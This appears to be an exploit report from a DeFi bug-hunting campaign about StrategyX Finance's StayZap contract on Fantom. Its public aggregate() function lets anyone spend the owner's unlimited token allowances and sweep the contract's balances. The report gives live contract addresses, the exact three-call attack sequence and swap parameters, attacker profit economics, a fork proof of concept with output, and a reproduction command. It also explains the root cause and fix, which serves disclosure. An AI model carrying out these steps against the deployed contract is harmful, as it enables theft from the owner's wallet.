# StrategyX Finance — StayZap `aggregate()` arbitrary-call drains owner allowances and contract dust (`strategyx-finance-stayzap-aggregate`)

- **Protocol:** StrategyX Finance (Fantom, chain id 250)
- **Track:** `farm-leverage` (DefiLlama category `Farm`)
- **Status:** EXTRACTABLE (no EX number assigned; parent assigns campaign EX ID)
- **Primary bug contract:** `StayZap` proxy `0x6D44b4391a814b1F7cB285667e6a2DEba6c4a66d` (proxy runtime hash `0xab87078d...`, implementation slot `0x3608...` = `0x7CA9A3bd5beFEc115b10c3cF18cD4aff53683fB3`, verified source `StayZap.sol`)
- **Also in scope / related:** owner/deployer `0x8d775D8a6cDcC6318e1771bF9d6881eBCa2a88D0`; STAY token `0xA5365f2E77bCe1cb2D42F5c808012C01b1548d3C`; USDC `0x04068DA6C83AFCFA0e13ba15A6696662335D5B75`; BOO `0x841FAD6EAe12c286d1Fd18d1d525DFfA75C7EFFE`; SpookySwap STAY/USDC pair `0x1EE8C2B1388DaEbF1fD7808FCc3c12C8bBf16f51`; DAO `0x3F3b7DF206E5348Aed67010A1824FCfEc94c2dFb` (holds 118.078M STAY); Farm proxy `0xa1D93770f2980d5743B71b0DF17b6046aE865195` (dust 1 FTM + 0.0167 TOMB); vesting locks `0x97c40a...`, `0x79cec0...`, `0x403e47...`; old STAYToken `0x84f4F5...`; STAYC `0x0ae0F7...`; other StayZap proxies/implementations (empty).
- **Pinned block:** Fantom block **124,541,357** (`0x76c59b5`), timestamp 1,798,437,445 (2026-12-28 UTC).
- **PoC:** `research/campaigns/remaining-defi-categories/waves/wave_39/work/strategyx-finance/poc/test/StrategyXStayZapPoC.t.sol` → `test_exploitStayZapAggregateDrainsOwnerAllowanceAndDust`
- **PoC output:** `research/campaigns/remaining-defi-categories/waves/wave_39/work/strategyx-finance/evidence/poc_output.txt`
- **Confidence:** HIGH (verified Sourcify source; deployed proxy+implementation state read and fork PoC executed)

## 1. Bug

`StayZap` inherits a Multicall-style `aggregate` function that is externally callable with no access control and executes **arbitrary external calls as the StayZap contract**:

```solidity
// StayZap.sol (implementation 0x7CA9..., verified Sourcify)
function aggregate(Call[] memory calls)
    public
    returns (uint256 blockNumber, bytes[] memory returnData)
{
    blockNumber = block.number;
    returnData = new bytes[](calls.length);
    for (uint256 i = 0; i < calls.length; i++) {
        (bool success, bytes memory ret) = calls[i].target.call(
            calls[i].callData
        );
        require(success, "Multicall aggregate: call failed");
        returnData[i] = ret;
    }
}
```

The proxy `0x6D44...` is owned by the deployer EOA `0x8d775...`. That owner previously approved the proxy as ERC-20 spender with unlimited allowances for WFTM, fUSDT, USDC, STAY, LP_STAY, LP13 and LP15. The proxy also holds stranded tokens (0.012145 USDC and 0.005813989 BOO). Because `aggregate` executes arbitrary calls with `msg.sender` inside the target token equal to the StayZap contract, any unprivileged external caller can:

1. call `STAY.transferFrom(owner, attacker, ownerSTAYBalance)` using the owner's unlimited allowance to the StayZap proxy;
2. call `USDC.transfer(attacker, usdcBalanceOfZap)` and `BOO.transfer(attacker, booBalanceOfZap)` to sweep the proxy's own dust;
3. sell the stolen STAY into the only STAY/USDC pair.

At the pinned block:
- Owner STAY balance: **794,807,205,232,244,334,485,654,710 wei** = 794,807,205.232244334485654710 STAY; owner allowance to `0x6D44...` is `type(uint256).max`.
- StayZap proxy USDC balance: **12,145** raw (0.012145 USDC, 6 decimals).
- StayZap proxy BOO balance: **5,813,989,164,039,028** raw (0.005813989 BOO, 18 decimals).
- STAY/USDC SpookySwap pair reserves: **1,564,312** USDC raw + **199,478,793,645,410,587,766,640** STAY raw.
- STAY total supply 1,000,000,000 STAY; no other STAY DEX pair has reserves (checked SpookySwap WFTM/USDC/fUSDT/TOMB/BOO/DAI/MIM; zero).

## 2. Path and demonstrated rate

An unprivileged caller (`attacker`) executes one `aggregate` call with three `Call` items:

1. `target = STAY`, `callData = transferFrom(0x8d775..., attacker, 794807205232244334485654710)`.
   - Allowance check is against `msg.sender = StayZap 0x6D44...`, whose allowance is `2^256-1`; succeeds and transfers the owner's entire 794.8M STAY to attacker.
2. `target = USDC`, `callData = transfer(attacker, 12145)`; sweeps proxy's 0.012145 USDC.
3. `target = BOO`, `callData = transfer(attacker, 5813989164039028)`; sweeps proxy's 0.005813989 BOO.

Then attacker transfers the 794.8M STAY to pair `0x1EE8...` and calls `swap(amount0Out = 1,563,917, amount1Out = 0, attacker, "")` (token0=USDC, token1=STAY; conservative 0.3% fee formula yields 1,563,917 raw USDC, 1 raw below exact max). Total attacker USDC = 1,563,917 + 12,145 = **1,576,062 raw = 1.576062 USDC**.

**PoC result at pinned block (foundry fork, exact log):**
```
[PASS] test_exploitStayZapAggregateDrainsOwnerAllowanceAndDust() (gas: 429378)
owner_stay_before: 794807205232244334485654710
zap_usdc_before: 12145
zap_boo_before: 5813989164039028
usdc_after_swap: 1576062
usdc_swap_out: 1563917
boo_stolen: 5813989164039028
```
No admin/owner key or privileged role is used. The attacker needs no starting capital (only Fantom gas).

**Net economics (attacker):**
- Gross realized value: 1.576062 USDC (plus 0.005813989 BOO, unpriced/dust) ≈ **$1.576**.
- Gas: 429,378 gas; Fantom gas price at pin ≈ 1.025 gwei = 0.0004401 FTM; at FTM ≈ $0.01671 → **≈ $0.0000074** gas. Even at 1,000 gwei gas cost is 0.4294 FTM ≈ $0.0072. Net positive **≈ $1.576 per call** at pin; can be repeated only by leftover reserves (pair reserve capped at 1.564312 USDC, so one call captures ~99.97% of the pool's USDC).
- Capital/flash fee: **$0** (ordinary EOA transaction, no flash loan, no bridging).
- Gate/trigger: none; requires only that owner's allowance and StayZap balances remain (both verified at pinned block). If owner revokes allowances or token balances/pair reserves are withdrawn, the finding closes; the exact falsifier is any call sequence where `aggregate` cannot execute `STAY.transferFrom(owner,...)` due allowance == 0 or proxy changed implementation.

## 3. Before/after state

- Before: `STAY.balanceOf(owner)=794807205232244334485654710`; `STAY.allowance(owner, StayZap)=max`; `USDC.balanceOf(StayZap)=12145`; `BOO.balanceOf(StayZap)=5813989164039028`; pair USDC reserve 1,564,312; attacker USDC 0.
- After `aggregate` + swap: owner STAY = 0; StayZap USDC = 0; StayZap BOO = 0; attacker USDC = **1,576,062**, BOO = **5,813,989,164,039,028**; pair USDC reserve ≈ 1 (405 wei remaining after 1,563,917 out); pair STAY reserve ≈ 795B STAY.

## 4. Root cause and fix

- **Root cause:** `StayZap` exposes a public `aggregate`/`tryAggregate`/`blockAndAggregate`/`tryBlockAndAggregate` arbitrary-call primitive that performs `call` as the contract itself instead of restricting to self-delegatecalls or trusted targets. Combined with owner's max ERC-20 allowances to the contract and unspent token dust, any caller can spend the owner's allowance and sweep contract balances.
- **Fix:** remove/disable `aggregate`/`tryAggregate`/`blockAndAggregate`/`tryBlockAndAggregate` from the zap contract; if multicall is needed, use `delegatecall` to self and restrict selectors, or add `onlyOwner`/target allowlist. Owner should revoke all token allowances to `0x6D44...` (WFTM, fUSDT, USDC, STAY, LP_STAY, LP13, LP15), withdraw/swap dust, and upgrade proxy implementation via ProxyAdmin `0x9732...` (currently owner devaddr `0x526f...`). Check all older StayZap proxies/implementations for the same pattern (only `0x6D44` implementation `0x7CA9` has `aggregate` selector `0x252dba42`; older proxies have zero allowances/balances).
- Secondary observation: other protocol contracts are empty/dust at pin; DAO `0x3F3b...` holds 118.078M STAY (staked/user balance) and vesting locks hold ~80.3M STAY; no unprivileged path was found to those; the only value-bearing DEX pair is capped at 1.564312 USDC.

## 5. Risks / caveats

- Realized profit is bounded by the shallow STAY/USDC pair reserve (**1.564312 USDC**); stolen STAY beyond what can be sold is worth ~0 at the margin. The finding is economically positive (~$1.576) because gas on Fantom is negligible; it is not a large-TVL exploit.
- Requires the 794.8M STAY owner allowance to StayZap 0x6D44 to still be max (verified at pinned block 124,541,357: `allowance=115792089237316195423570985008687907853269984665640564039457584007913129639935` for STAY/WFTM/fUSDT/USDC).
- No signature/permit or private key needed; `aggregate` calldata is normal external transaction from any EOA. No state override or role simulation used. The PoC uses the deployed proxy/implementation and on-chain reserves at the pinned block; no mainnet broadcast.
- No other STAY DEX pools exist at pin; if another pool is added, profit would increase. If owner revokes allowance/upgrades proxy, the vector closes.

## 6. Reproduction

```bash
cd research/campaigns/remaining-defi-categories/waves/wave_39/work/strategyx-finance/poc
forge test --fork-url https://rpcapi.fantom.network --fork-block-number 124541357 \
  --match-test test_exploitStayZapAggregateDrainsOwnerAllowanceAndDust -vv
```
Expected: `[PASS]` with `usdc_after_swap: 1576062`, `usdc_swap_out: 1563917`, `boo_stolen: 5813989164039028`, gas ~429k. Evidence saved at `../evidence/poc_output.txt`; pinned state reads and lineage in `../../../../addresses/strategyx-finance.json` and `work/strategyx-finance/`.
